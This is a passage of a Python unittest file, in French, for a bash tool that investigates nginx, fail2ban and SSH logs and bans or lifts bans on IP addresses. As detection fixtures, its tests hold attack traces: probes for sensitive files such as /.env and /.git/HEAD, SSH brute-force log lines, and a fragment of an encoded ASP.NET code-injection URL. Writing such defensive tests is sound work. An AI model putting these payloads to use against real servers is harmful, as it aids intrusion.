        for morceau in ("URL suspectes à l'origine du bannissement", "traces_fail2ban_ip", "RAISON_OF", "[ATTN]"):
            self.assertIn(morceau, justif)
        fonction = src[src.index("urls_suspectes_ip() {"):src.index("traces_fail2ban_ip() {")]
        for source in ("urls_refusees", "access.sel", "catchall"):
            self.assertIn(source, fonction)

    def test_unban_recommended_lecture_partagee_inclut_les_adresses_en_cache(self):
        """2.141 : la lecture partagée garde les lignes de TOUTES les adresses bannies ; une adresse tirée du cache affichait « aucune URL suspecte »."""
        with open(self.prog, encoding="utf-8") as f:
            src = f.read()
        bloc = src[src.index("# --- --unban-recommended :"):src.index("# --- --unban-expired")]
        self.assertIn('lot_preparer "${IPS_TRIEES[@]}"', bloc)
        self.assertNotIn('lot_preparer "${a_enqueter[@]}"', bloc)
        self.assertIn('enqueter_lot "${a_enqueter[@]}"', bloc)

    def test_traces_fail2ban_ip(self):
        """2.141 : détections et bannissements de l'adresse par jail, tirés de fail2ban.log, montrés avant la question."""
        with open(self.prog, encoding="utf-8") as f:
            src = f.read()
        fonction = src[src.index("traces_fail2ban_ip() {"):src.index("# afficher_justification IP")]
        with tempfile.TemporaryDirectory(prefix="test-rlq-f2b-") as d:
            log = os.path.join(d, "fail2ban.log")
            with open(log, "w", encoding="utf-8") as f:
                f.write("2026-12-08 10:00:01,1 fail2ban.filter [9]: INFO    [nginx-blocked-probes] Found 20.217.192.216 - 2026-12-08 10:00:01\n"
                        "2026-12-09 14:20:59,1 fail2ban.filter [9]: INFO    [nginx-blocked-probes] Found 20.217.192.216 - 2026-12-09 14:20:59\n"
                        "2026-12-09 14:21:00,1 fail2ban.actions [9]: NOTICE  [nginx-blocked-probes] Ban 20.217.192.216\n"
                        "2026-12-09 14:21:00,1 fail2ban.filter [9]: INFO    [nginx-blocked-probes] Found 20.217.192.2160 - x\n"
                        "2026-12-09 14:22:00,1 fail2ban.filter [9]: INFO    [sshd] Found 1.2.3.4 - x\n")
            bash = ('lire_chrono() { cat -- "$@"; }\n' + fonction + '\ntraces_fail2ban_ip 20.217.192.216\n')
            r = subprocess.run(["bash", "-c", bash], capture_output=True, text=True, env=dict(os.environ, FAIL2BAN_LOG_FILE=log))
        self.assertEqual(r.stdout.strip(), "nginx-blocked-probes : 2 détections, 1 bannissements (2026-12-08 -> 2026-12-09)", r.stderr)

    def test_unban_low_score_la_levee_exige_le_verdict_de_l_enquete(self):
        """2.81 : le code ne lève une adresse que si l'enquête dit « LEVER LE BANNISSEMENT », même avec --yes."""
        with open(self.prog, encoding="utf-8") as f:
            src = f.read()
        bloc = src[src.index("# --- --unban-recommended :"):src.index("# --- --unban-expired")]
        self.assertIn('VERDICT_OF[$ip]:-}" != "LEVER LE BANNISSEMENT"', bloc)
        self.assertLess(bloc.index("verdict_par_enquete"), bloc.index('VERDICT_OF[$ip]:-}" != "LEVER'))
        self.assertLess(bloc.index('VERDICT_OF[$ip]:-}" != "LEVER'), bloc.index('if [[ "$ASSUME_YES" == "1" ]]'))
        self.assertNotIn("evaluer_bannissement", bloc, "2.85: no logic of its own, only the investigation")

    @unittest.skipUnless(os.geteuid() == 0, "--unban-recommended exige root")
    def test_unban_low_score_ordre_numerique_des_ip(self):
        """2.51 : les IP sont listées dans l'ordre numérique (13.x avant 104.x), pas dans l'ordre alphabétique."""
        self.mock("fail2ban-client", 'case "$1 $2" in "ping ") exit 0;; "status ") echo \'`- Jail list:\tjail-a\';; '
                                     '"status jail-a") echo "|- Banned IP list:\t104.8.8.8 13.8.8.8 9.1.1.1";; *) exit 0;; esac')
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-recommended", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        ordre = [out.index(ip) for ip in ("9.1.1.1", "13.8.8.8", "104.8.8.8")]
        self.assertEqual(ordre, sorted(ordre), "ordre numérique attendu : 9.x, 13.x, 104.x")

    def test_rafale_du_service_worker_ne_compte_pas_mais_une_vraie_rafale_oui(self):
        """2.52 : les pages préchargées par le service worker (Referer .../service-worker.js) ne forment pas une rafale
        humaine ; le même volume de pages sans ce Referer reste une rafale (témoin)."""
        sw = "https://www.rencontres-linux.quebec/en_CA/event/service-worker.js"
        self.add(*(f'198.51.100.61 - - [26/Oct/2026:10:00:00 -0400] "GET /en_CA/event/page-{i} HTTP/1.1" 200 512 "{sw}" "{CHROME}"\n'
                   for i in range(16)))
        self.add(*(acc("198.51.100.62", "26/Oct/2026", "10:00:00", f"/en_CA/event/page-{i}", 200, CHROME) for i in range(16)))
        _, prefetch, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "198.51.100.61", "--no-prompt"])
        self.assertNotRegex(prefetch, r"Rafale : \d+ pages distinctes")
        self.assertIn("au plus 0 pages", prefetch)
        _, vraie, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", "198.51.100.62", "--no-prompt"])
        self.assertRegex(vraie, r"Rafale : 16 pages distinctes")

    def test_404_des_icones_du_menu_applications_ne_sont_pas_des_erreurs(self):
        """2.100 : un utilisateur interne ouvre Applications : 40 icônes /MODULE/static/description/icon.png en 404 (modules inscrits dans la base, sans
        code sur le disque, 2026-11-22). Ce n'est pas un « taux d'erreurs » hostile ; 40 pages 404 qui ne sont pas des fichiers statiques le restent (témoin)."""
        apps = "https://www.rencontres-linux.quebec/odoo/action-38"
        self.add(*(f'198.51.100.71 - - [26/Oct/2026:10:00:01 -0400] "GET /openeducat_m{i}/static/description/icon.png HTTP/1.1" 404 9780 "{apps}" "{CHROME}"\n'
                   for i in range(40)))
        self.add(*(acc("198.51.100.71", "26/Oct/2026", "10:00:00", f"/odoo/action-{i}", 200, CHROME) for i in range(5)))
        self.add(*(acc("198.51.100.72", "26/Oct/2026", "10:00:00", f"/page-{i}", 404, CHROME) for i in range(40)))
        _, icones, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "198.51.100.71", "--no-prompt"])
        self.assertIn("Taux d'erreurs : 0/45 (hors 429)", icones)
        _, pages, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "198.51.100.72", "--no-prompt"])
        self.assertNotIn("Taux d'erreurs : 0/", pages)
        self.assertIn("Taux d'erreurs élevé : 40/40", pages)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_icones_du_capteur_catchall_ne_justifient_pas_le_bannissement(self):
        """2.52 : apple-touch-icon et favicon.ico reçus du capteur catch-all (ancien nom de serveur) ne sont pas hostiles :
        sans autre trace, l'IP est proposée à la levée au lieu d'être justifiée."""
        self._bannissements()
        with open(os.path.join(self.d, "rules"), "a") as f:
            f.write("INPUT -s 198.51.100.60 -j DROP\n")
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.writelines(catchall("198.51.100.60", "26/Oct/2026", p, "com.apple.WebKit.Networking")
                         for p in ("/apple-touch-icon.png", "/apple-touch-icon-precomposed.png", "/favicon.ico"))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        # 2.85: the verdict is the one of --investigate (the icon requests are not hostile: nothing justifies the ban any more)
        apres = out[out.index("] 198.51.100.60 "):].split("\n--- [")[0]
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", apres)
        self.assertNotIn("Bannissement JUSTIFIÉ", apres)

    def test_ban_ufw_inactif_utilise_iptables_et_sauvegarde_sans_f2b(self):
        """1.27 : ufw installé mais inactif utilisé à tort ; règles non sauvegardées ; chaînes fail2ban à exclure."""
        self.mock("ufw", '[[ "$1" == status ]] && echo "Status: inactive"; echo "ufw $*" >> ' + self.d + "/ufw.log")
        v4 = self.path("etc-iptables", "rules.v4")
        self.mock("netfilter-persistent", f'{{ echo ":f2b-sshd - [0:0]"; echo "-A INPUT -j f2b-sshd"; '
                                          f'sed "s/^/-A /" {self.d}/rules; }} > {v4}')
        self._preuves_sqli("203.0.113.10")
        rc, out, _ = self.run_cmd(["bash", self.prog, "--ban", "203.0.113.10", "--yes"])
        self.assertEqual(rc, 0)
        self.assertIn("Règle iptables ajoutée", out)
        self.assertFalse(os.path.exists(os.path.join(self.d, "ufw.log")) and "deny" in open(os.path.join(self.d, "ufw.log")).read())
        sauvegarde = open(v4).read()
        self.assertIn("203.0.113.10", sauvegarde)
        self.assertNotIn("f2b-", sauvegarde)

    def test_ban_installe_iptables_persistent_s_il_manque(self):
        """Pas de ufw ni d'outil de sauvegarde : le paquet est installé (root, apt) puis les règles sont enregistrées — au lieu de seulement conseiller de l'installer."""
        if os.geteuid() != 0:
            self.skipTest("l'installation de paquets demande root")
        v4 = self.path("etc-iptables", "rules.v4")
        self.mock("apt-get", f'echo "$@" >> {self.d}/apt.log; printf "#!/bin/bash\\nsed s/^/-A\\ / {self.d}/rules > {v4}\\n" > {self.bin}/netfilter-persistent; chmod +x {self.bin}/netfilter-persistent')
        self._preuves_sqli("203.0.113.11")
        rc, out, _ = self.run_cmd(["bash", self.prog, "--ban", "203.0.113.11", "--yes"])
        self.assertEqual(rc, 0, out)
        self.assertIn("installation de iptables-persistent et ipset-persistent", out)
        self.assertIn("install -y iptables-persistent ipset-persistent", open(os.path.join(self.d, "apt.log")).read())
        self.assertIn("203.0.113.11", open(v4).read())
        self.assertNotIn("mémoire seulement", out)

    def test_ban_nftables_persistant_n_installe_rien(self):
        """2.128 : nftables charge rlq-bans.conf au démarrage : la règle est permanente, apt n'est jamais appelé."""
        if os.geteuid() != 0:
            self.skipTest("--ban exige root")
        open(self.nft_conf, "w").write('include "/etc/nftables.d/*.conf"\n')
        self.mock("systemctl", '[[ "$1 $2" == "is-enabled nftables" ]] && exit 0; exit 1')
        self.mock("apt-get", f'echo "$@" >> {self.d}/apt.log')
        self._preuves_sqli("203.0.113.12")
        rc, out, _ = self.run_cmd(["bash", self.prog, "--ban", "203.0.113.12", "--yes"])
        self.assertEqual(rc, 0, out)
        self.assertIn("nftables charge", out)
        self.assertNotIn("iptables-persistent", out)
        self.assertFalse(os.path.exists(os.path.join(self.d, "apt.log")), "apt ne doit pas être appelé")

    def test_pas_d_alerte_nftables_quand_iptables_persistent_garde_les_regles(self):
        """2.199 (Odoo PROD, 2026-12-23): "nftables ne charge pas ... bannissement non conservé", twice in yellow, at each ban and each LIFT, although
        netfilter-persistent keeps the rules. Without any tool that keeps them, the warning stays."""
        if os.geteuid() != 0:
            self.skipTest("--ban exige root")
        self.mock("nft", "exit 0")
        self.mock("iptables", f'F={self.d}/rules; touch $F; case "$1" in -S) sed "s/^/-A /" $F;; -C) shift; grep -qxF -- "$*" $F;; '
                              '-I) shift; echo "$*" >> $F;; -D) shift; grep -vxF -- "$*" $F > $F.n; cat $F.n > $F;; esac')
        self.mock("netfilter-persistent", "exit 0")
        self._preuves_sqli("203.0.113.14")
        for action in ("--ban", "--unban"):
            rc, out, err = self.run_cmd(["bash", self.prog, action, "203.0.113.14", "--yes", "--lang", "fr"])
            self.assertEqual(rc, 0, out + err)
            self.assertIn("Règles sauvegardées (netfilter-persistent", out, action)
            self.assertNotIn("nftables ne charge pas", out + err, action)
        self.mock("netfilter-persistent", "exit 0")
        os.remove(os.path.join(self.bin, "netfilter-persistent"))
        self.mock("dpkg", '[[ "$1 $2" == "-s yunohost" ]] && exit 0; exit 1')
        self._preuves_sqli("203.0.113.15")
        _, out, err = self.run_cmd(["bash", self.prog, "--ban", "203.0.113.15", "--yes", "--lang", "fr"])
        self.assertIn("nftables ne charge pas", out + err)

    def test_ban_yunohost_n_installe_pas_iptables_persistent(self):
        """2.128 : YunoHost est en conflit avec iptables-persistent : apt n'est jamais appelé, un conseil nftables est affiché."""
        if os.geteuid() != 0:
            self.skipTest("--ban exige root")
        self.mock("dpkg", '[[ "$1 $2" == "-s yunohost" ]] && exit 0; exit 1')
        self.mock("apt-get", f'echo "$@" >> {self.d}/apt.log')
        self._preuves_sqli("203.0.113.13")
        rc, out, _ = self.run_cmd(["bash", self.prog, "--ban", "203.0.113.13", "--yes"])
        self.assertEqual(rc, 0, out)
        self.assertIn("YunoHost est installé", out)
        self.assertIn("inclure /etc/nftables.d/*.conf", out)
        self.assertNotIn("installation de iptables-persistent", out)
        self.assertFalse(os.path.exists(os.path.join(self.d, "apt.log")), "apt ne doit pas être appelé")

    def test_environnement_lab_detecte(self):
        """[3] Le journal du site « lab » (rencontres_linux_quebec_lab-access.log) est reconnu comme prod et dev."""
        os.remove(self.access)
        lab = os.path.join(self.logs, "rencontres_linux_quebec_lab-access.log")
        open(lab, "w").close()
        open(os.path.join(self.logs, "rencontres_linux_quebec_lab-error.log"), "w").close()
        rc, out, err = self.run_cmd(["bash", self.prog, "--history-active", "--no-prompt"])
        self.assertNotIn("aucun fichier /var/log", err)
        self.assertIn("Rapport nginx — lab", out)                                  # the detected environment is "lab"
        open(self.access, "w").close()                                                  # prod AND lab: the auto-detection does not choose
        rc, out, err = self.run_cmd(["bash", self.prog, "--history-active", "--no-prompt"])
        self.assertEqual(rc, 1)
        self.assertIn("plusieurs jeux de logs (prod lab)", err)

    def test_robot_inoffensif_jamais_propose_et_url_affichees(self):
        """1.33 : faux positif réel — 11.68.110.86, 3/7 avec seulement des signes d'AUTOMATISATION (outil de
        script, double identité, hébergeur) pour 3 visites de /events. Proposition seulement avec un signe d'hostilité."""
        self.mock("host", '[[ "$1" == 11.68.110.86 ]] && echo "x pointer 86.110.68.11.bc.googleusercontent.com."')
        self.add(acc("11.68.110.86", "27/Sep/2026", "03:04:47", "/events", 403, "python-requests/2.33.0"),
                 acc("11.68.110.86", "27/Sep/2026", "03:37:43", "/events", 303, "Mozilla/5.0"),
                 acc("11.68.110.86", "27/Sep/2026", "03:37:43", "/en_CA/events", 200, "Mozilla/5.0"),
                 acc("11.68.110.86", "27/Sep/2026", "04:00:17", "/events", 303, "Mozilla/5.0 (compatible; DocsalotResearch/1.0)"),
                 acc("11.68.110.86", "27/Sep/2026", "04:00:18", "/en_CA/events", 200, "Mozilla/5.0 (compatible; DocsalotResearch/1.0)"))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.68.110.86", "--no-prompt"])
        self.assertIn("3x /events", out)
        self.assertIn("2x /en_CA/events", out)
        self.assertIn("Signes d'hostilité : 0", out)
        self.assertIn("pas de bannissement proposé", out)
        self.assertNotIn("bannissement recommandé", out)

    def test_291_balayage_systematique_et_ua_incomplet_jamais_leves(self):
        """2.91 : toutes les combinaisons de filtres d'une liste, reprises sous plusieurs préfixes de langue, avec un User-Agent sans « KHTML, like Gecko »
        (cas de 125.59.124.161) : signes d'hostilité, verdict jamais « lever ». Un visiteur qui lit quelques pages n'en reçoit aucun."""
        ip = "11.68.110.90"
        faux_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        urls = ["/event", "/blog", "/contactus", "/shop/cart", "/web/login"]
        urls += [f"/event?tags=%5B{a}%5D" for a in range(1, 14)] + [f"/event?tags=%5B{a},+{b}%5D" for a in range(1, 14) for b in range(1, 14) if a != b]
        urls += [f"/es{u}" for u in urls[:5]] + [f"/en_CA{u}" for u in urls[:5]] + [f"/es/event?tags=%5B{a}%5D" for a in range(1, 14)]
        self.add(*(acc(ip, "27/Sep/2026", f"05:{(k // 60) % 60:02d}:{k % 60:02d}", u, 200, faux_ua) for k, u in enumerate(urls * 1)))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertRegex(out, r"\[✓\] Balayage systématique : \d+ URL distinctes, dont \d+ variantes de requête de /event")
        self.assertIn("User-Agent de navigateur incomplet", out)
        self.assertNotIn("Verdict : LEVER LE BANNISSEMENT", out)
        calme = "11.68.110.91"
        self.add(*(acc(calme, "27/Sep/2026", f"06:00:0{k}", u, 200, CHROME) for k, u in enumerate(["/event", "/blog", "/es/event"])))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", calme, "--no-prompt"])
        self.assertIn("[ ] Balayage systématique : non", out)
        self.assertIn("[ ] User-Agent de navigateur incomplet : non", out)

    def _bans_fail2ban(self, ip, n, jail="nginx-badrequests"):
        os.makedirs(self.path("f2b"), exist_ok=True)
        self.write("f2b/fail2ban.log", "".join(f"2026-12-0{k + 1} 12:36:56,220 fail2ban.actions [812]: NOTICE  [{jail}] Ban {ip}\n" for k in range(n)))
        self.env["FAIL2BAN_LOG_FILE"] = self.path("f2b", "fail2ban.log")

    def test_2140_recidive_fail2ban_ajoute_un_point_sans_hostilite(self):
        """2.140 : bannie 3 fois par fail2ban (seuil F2B_REPEAT_BANS) : +1 au score. Cas de 34.59.48.166 (2026-12-09, « 1eye AI Bot ») : rafale de
        16 pages et serveur loué = 2/7 ; la récidive le porte à 3/7, mais sans signe d'hostilité aucun bannissement n'est proposé."""
        ip = "11.55.161.77"         # DNS mock: *.bc.googleusercontent.com (rented server)
        pages = ["/about", "/about-us", "/case-studies", "/company", "/contact", "/customers", "/industries", "/platform",
                 "/pricing", "/product", "/products", "/services", "/solutions", "/what-we-do", "/who-we-are", "/"]
        self.add(*(acc(ip, "09/Dec/2026", f"12:36:4{k // 2}", u, 200 if u == "/" else 404, "Mozilla/5.0 (1eye AI Bot)") for k, u in enumerate(pages)))
        self._bans_fail2ban(ip, 3)
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertIn("[✓] Récidive : bannie 3 fois par fail2ban (seuil : 3)", out)
        self.assertIn("Récidive : récidive : bannie 3 fois par fail2ban (compte dans le score, pas un signe d'hostilité)", out)
        self.assertIn("Signes d'hostilité : 0", out)
        self.assertIn("Score 3/7", out)
        self.assertIn("signes d'AUTOMATISATION seulement", out)
        self.assertNotIn("bannissement recommandé", out)
        # under the threshold: the line is shown, nothing is added
        self._bans_fail2ban(ip, 2)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertIn("[ ] Récidive : bannie 2 fois par fail2ban (seuil : 3)", out)
        self.assertIn("Score 2/7", out)
        # 0: never counted
        self._bans_fail2ban(ip, 5)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", "--f2b-repeat-bans", "0"])
        self.assertNotIn("Récidive :", out)
        self.assertIn("Score 2/7", out)
        rc, _, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", "--f2b-repeat-bans", "x"])
        self.assertNotEqual(rc, 0)
        self.assertIn("--f2b-repeat-bans attend un entier >= 0", err)

    def test_2140_recidive_porte_une_adresse_hostile_au_seuil(self):
        """2.140 : avec un signe d'hostilité (User-Agent de navigateur incomplet) et un serveur loué (2/7), la récidive donne 3/7 : bannissement
        recommandé. La raison « revient malgré N bannissements » n'est pas répétée dans le verdict (déjà dans les motifs du score)."""
        ip = "11.55.161.77"
        faux_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        self.add(*(acc(ip, "09/Dec/2026", f"13:{k:02d}:00", u, 200, faux_ua) for k, u in enumerate(["/event", "/blog", "/shop", "/forum"] * 5)))     # 20: threshold of the clue
        self._bans_fail2ban(ip, 1)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertIn("Score 2/7", out)
        self.assertNotIn("bannissement recommandé", out)
        self._bans_fail2ban(ip, 4)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertIn("[✓] Récidive : bannie 4 fois par fail2ban", out)
        self.assertIn("Score 3/7 : bannissement recommandé", out)
        self.assertNotIn("revient malgré 4 bannissements", out)

    def test_283_aucun_avertissement_awk_et_nature_des_requetes(self):
        """2.83 : STATIC_RE passe à awk par ENVIRON (pas -v : « awk: warning: escape sequence » et expression déformée). Les fichiers statiques
        restent écartés de la nature des requêtes, qui reste détectée (découverte de flux RSS)."""
        ip = "11.68.110.87"
        self.add(*(acc(ip, "27/Sep/2026", f"03:0{k}:00", u, 404, "Mozilla/5.0") for k, u in enumerate(["/rss", "/feed", "/atom.xml", "/main.js", "/logo.png"])))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertNotIn("awk:", out + err)
        self.assertIn("découverte de flux RSS", out)

    def test_284_formulaires_de_compte_signales_sans_score(self):
        """2.84 : 10 requêtes ou plus à /web/reset_password et /web/signup sont signalées dans l'analyse (information), sans ajouter de signe d'hostilité."""
        ip = "11.68.110.88"
        self.add(*(acc(ip, "27/Sep/2026", f"03:{k // 60:02d}:{k % 60:02d}", u, 200, "SofyaBot/1.0 (+https://sofya.co/bot)")
                   for k, u in enumerate(["/web/reset_password", "/fr/web/reset_password", "/web/signup", "/en_CA/web/signup?redirect=%2Fblog%2Fa"] * 4)))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertIn("formulaires de compte : 16 requêtes à /web/reset_password ou /web/signup", out)
        self.assertIn("Signes d'hostilité : 0", out)
        ip2 = "11.68.110.89"
        self.add(*(acc(ip2, "27/Sep/2026", f"04:00:0{k}", "/web/signup", 200, "Mozilla/5.0") for k in range(3)))
        _, out2, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip2, "--no-prompt"])
        self.assertNotRegex(out2, r"formulaires de compte : \d+ requêtes", "sous 10 requêtes : pas de note")      # not the checklist line "Envois des formulaires de compte : 0"

    def test_signe_d_hostilite_toujours_propose(self):
        """Un vrai scanner (recherches de .env, .git… en 403) reste proposé : la nouvelle règle ne rate pas les attaques."""
        for p in ("/.env", "/.git/HEAD", "/wp-login.php", "/phpmyadmin/", "/config.php"):
            self.add(*(acc("11.83.10.20", "25/Sep/2026", f"07:12:1{k}", f"{p}?x={k}", 403, "curl/8.5.0") for k in range(4)))
        _, out, _ = self.report()
        bloc = self.ip_block(out, "11.83.10.20")
        self.assertIn("bannissement recommandé", bloc)
        self.assertRegex(bloc, r"Signes d'hostilité : [1-9]")

    def _enquete_ssh(self, ip, lignes, *options):
        """--investigate of an address banned by the sshd jail that never asked for a page."""
        self.mock("journalctl", "case \"$*\" in *ssh.service*) cat <<'FIN'\n" + "".join(lignes) + "FIN\n;; esac")
        self.mock("sshd", "echo port 22")
        self.mock("fail2ban-client", 'case "$1 $2" in "ping ") exit 0;; "status ") printf "%s\\n" "\\`- Jail list:\tsshd";; '
                                     f'"status sshd") echo "|- Banned IP list:\t{ip}";; *) exit 0;; esac')
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", *options])
        return re.sub(r"\x1b\[[0-9;]*m", "", out + err)

    def test_attaque_ssh_sans_requete_web_jamais_levee(self):
        """2.191 (43.228.157.168, 2026-12-22): 770 SSH attempts on unknown accounts and no request to the site gave "no trace, score 0/7, LEVER LE
        BANNISSEMENT". Now a strong sign: the ban of fail2ban stays."""
        ip = "11.228.157.168"
        essais = [f"2026-12-20T02:{k:02d}:17-0500 bbb sshd[{k}]: Invalid user test{k} from {ip} port {33000 + k}\n" for k in range(12)]
        out = self._enquete_ssh(ip, essais, "--lang", "fr")
        self.assertIn("Port attaqué : 22 (", out)
        self.assertIn("12 tentatives de connexion SSH", out)
        self.assertIn("Verdict : LAISSER À FAIL2BAN", out)
        self.assertNotIn("LEVER LE BANNISSEMENT", out)
        self.assertNotIn("aucune trace dans les journaux", out)
        self.assertNotIn("URGENT", out)
        out = self._enquete_ssh(ip, essais + [f"2026-12-20T03:00:00-0500 bbb sshd[99]: Accepted password for test from {ip} port 40000 ssh2\n"], "--lang", "fr")
        self.assertIn("URGENT : 1 connexion(s) SSH réussie(s)", out)
        self.assertNotIn("LEVER LE BANNISSEMENT", out)

    def test_jail_sshd_en_cours_laisse_expirer(self):
        """2.202 (183.214.118.105, 2026-12-24): 5 attempts on "user" (unknown) in 10 seconds, held by the sshd jail: the lift was proposed, because fail2ban
        bans before the 10 attempts of a strong sign. A successful login (a member) or fewer than 3 such attempts: lift as before."""
        ip = "11.214.118.105"
        essai = lambda k, compte="user": f"2026-12-24T01:25:{11 + k}-0500 bbb sshd[{k}]: Invalid user {compte} from {ip} port {33000 + k}\n"
        out = self._enquete_ssh(ip, [essai(k) for k in range(5)], "--lang", "fr")
        self.assertIn("Verdict : LAISSER À FAIL2BAN", out)
        self.assertIn("bannie par le jail sshd pour des essais sur des comptes inconnus ou root", out)
        self.assertNotIn("--unban", out)
        self.assertIn("Verdict: LEAVE IT TO FAIL2BAN", self._enquete_ssh(ip, [essai(k) for k in range(5)], "--lang", "en"))
        reussie = f"2026-12-24T01:30:00-0500 bbb sshd[99]: Accepted password for martial from {ip} port 40000 ssh2\n"
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", self._enquete_ssh(ip, [essai(k) for k in range(5)] + [reussie], "--lang", "fr"))
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", self._enquete_ssh(ip, [essai(k, "martail") for k in range(2)], "--lang", "fr"))

    def test_quelques_mots_de_passe_ssh_oublies_restent_leves(self):
        """2.191: a person who mistyped the password of an account that exists is not an attacker: the ban can still be lifted."""
        ip = "11.228.157.169"
        out = self._enquete_ssh(ip, [f"2026-12-20T02:0{k}:17-0500 bbb sshd[{k}]: Failed password for martial from {ip} port {33000 + k} ssh2\n" for k in range(6)],
                                "--lang", "fr")
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", out)
        self.assertIn("SSH seulement : 6 tentative(s) refusée(s), dont 0 sur un compte inconnu ou root", out)

    def test_injection_de_code_asp_net_dans_l_adresse(self):
        """2.189 (20.230.118.71, 2026-12-20): 32 different URLs of an ASP.NET code injection. The list cut at 100 characters showed ONE URL, no sign of
        attack, and the date of the burst was 20/Dec/2026:19:37:2x."""
        ip = "11.230.118.71"
        debut = ("/(X(A))/a:%E2%80%9D,1)%E2%80%A8%23If%20N=0%E2%80%A8%23Const%20N=1%E2%80%A8End%20Sub%E2%80%A8Dim%20z=G%E2%80%A8Function%20G"
                 "%E2%80%A8Dim%20c=HttpContext.Current%E2%80%A8/.../.../Windows/WinSxS/amd64_")
        self.add(*(acc(ip, "20/Dec/2026", f"19:37:2{k % 4}", f"{debut}{k}/error.aspx/sss/..?x", 404, "bissa-nemesiis/1.0") for k in range(32)))
        for lang, attendus in (("fr", ("Rafale : 32 pages distinctes en 10 s (20 Dec 2026 19:37:2x) - un humain lit", "[...] (32 URL différentes)",
                                       "Balayage systématique : non (32 URL distinctes)", "Recherche de fichiers sensibles : 32 requêtes")),
                               ("en", ("Burst: 32 distinct pages in 10 s (20 Dec 2026 19:37:2x) - a human reads", "[...] (32 different URLs)"))):
            _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", "--lang", lang])
            out = re.sub(r"\x1b\[[0-9;]*m", "", out)
            for attendu in attendus:
                self.assertIn(attendu, out)
            self.assertNotIn("20/Dec/2026:19", out)
            self.assertNotIn("WinSxS", out)                                  # the examples of the justification are cut too
        self.assertEqual(out.count("(X(A))"), out.count("(X(A))/a:%E2%80%9D,1)%E2%80%A8%23If%20N=0"))

    def test_adresses_longues_ordinaires_ne_sont_pas_une_injection(self):
        """2.189: ordinary pages with parentheses or a long query are not an ASP.NET injection; one long URL has no "different URLs"."""
        ip = "11.230.118.72"
        longue = "/event/rencontre-(linux)-12/register?" + "utm_source=lettre&" * 8
        self.add(*(acc(ip, "20/Dec/2026", f"10:0{k}:00", longue, 200, CHROME) for k in range(4)),
                 *(acc(ip, "20/Dec/2026", f"11:0{k}:00", "/blog/fonction-f(x)-et-s(t)", 200, CHROME) for k in range(4)))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", "--lang", "fr"])
        self.assertIn("Recherche de fichiers sensibles : 0 requêtes", out)
        self.assertIn("Balayage systématique : non (2 URL distinctes)", out)
        self.assertRegex(out, r"4x /event/rencontre-\S+ \[\.\.\.\]\n")
        self.assertNotIn("URL différentes", out)

    def test_une_seule_rafale_ne_fait_pas_recommander_le_bannissement(self):
        """2.93 : 15 pages en 10 s d'une adresse, sans autre signe d'hostilité (un robot qui lit vite) : ni « bannissement recommandé »,
        ni verdict BANNIR ; la rafale reste affichée comme signe d'automatisation."""
        self.add(*(acc("198.51.100.70", "26/Oct/2026", "10:00:00", f"/en_CA/event/page-{i}", 200, CHROME) for i in range(15)))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "198.51.100.70", "--no-prompt"])
        self.assertRegex(out, r"Rafale : 15 pages distinctes")
        self.assertIn("Signes d'hostilité : 0", out)
        self.assertNotIn("bannissement recommandé", out)
        self.assertNotIn("Verdict : BANNIR", out)

    def test_robots_txt_refuse_n_est_pas_compte_comme_une_attaque(self):
        """2.93 : /robots.txt refusé en 404 (blocked-probes.log) n'est ni une preuve de refus, ni une recherche de fichiers sensibles."""
        ip = "198.51.100.71"
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.writelines(f'{ip} - - [26/Oct/2026:09:00:0{i} +0000] "GET /robots.txt HTTP/1.1" 404 146 "-" "Ruby" host="www.exemple.org"\n'
                         for i in range(3))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertNotIn("tentatives d'accès à des fichiers sensibles", out)
        self.assertNotIn("Requêtes REFUSÉES par nginx : 3", out)
        self.assertNotIn("bannissement recommandé", out)

    def test_108_fichiers_de_decouverte_ne_sont_pas_des_preuves(self):
        """2.108 : le robot banni le 2026-12-06 : ai-plugin.json, gpc.json, ucp, ads.txt, llms.txt refusés par nginx (avant la configuration 1.36)
